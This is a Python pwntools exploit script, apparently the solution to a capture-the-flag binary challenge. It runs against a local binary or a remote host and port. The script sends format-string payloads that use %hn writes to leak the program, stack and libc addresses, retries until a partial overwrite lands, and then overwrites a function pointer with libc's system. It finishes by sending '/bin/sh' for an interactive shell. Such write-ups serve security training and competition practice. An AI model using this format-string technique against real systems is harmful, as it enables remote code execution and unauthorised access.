from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)
_arch = 64

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

chall = conn()

def check():
    chall.interactive()
    exit()

def _craft_fmt(value):
    value.sort()
    payload = b''
    last = 0
    _post = 17
    for i in value:
        payload += b'%' + str(i[0] - last).encode() + b'c'
        payload += b'%' + str(_post).encode() + b'$hn'
        _post += 1
        last = i[0]
    payload += b'\x00' * (0x51 - len(payload))
    for i in value:
        payload += p(i[1])
    payload += b'\x00'
    return payload

def main():
    global chall
    while(True):
        payload = b'%' + str(0x1249).encode() + b'c'
        payload += b'%17$hn'
        payload += b'|%22$p|%30$p|%33$p|'
        payload += b'\x00' * (0x51 - len(payload))
        payload += b'\x18\x40'
        chall.send(payload)
        try:
            chall.recvuntil(b'|')
        except:
            chall.close()
            chall = conn()
            continue
        exe.address = int(chall.recvuntil(b'|')[:-1].decode(), 16) - 0x3df0
        if exe.address & 0xf000:    # a crash is missing, but the write went to the wrong page
            chall.close()
            chall = conn()
            continue
        _stack = int(chall.recvuntil(b'|')[:-1].decode(), 16)
        libc.address = int(chall.recvuntil(b'|')[:-1].decode(), 16) - 0x2a28b
        log.info(f"Base: {hex(exe.address)}\nStack: {hex(_stack)}\nLibc: {hex(libc.address)}")
        payload = _craft_fmt([(libc.sym['system'] & 0xffff, exe.address + 0x4020), ((libc.sym['system'] >> 8) & 0xffff, exe.address + 0x4021)])
        chall.sendline(payload)
        sleep(1)
        chall.sendline(b'/bin/sh\x00')
        check()

if __name__ == "__main__":
    main()
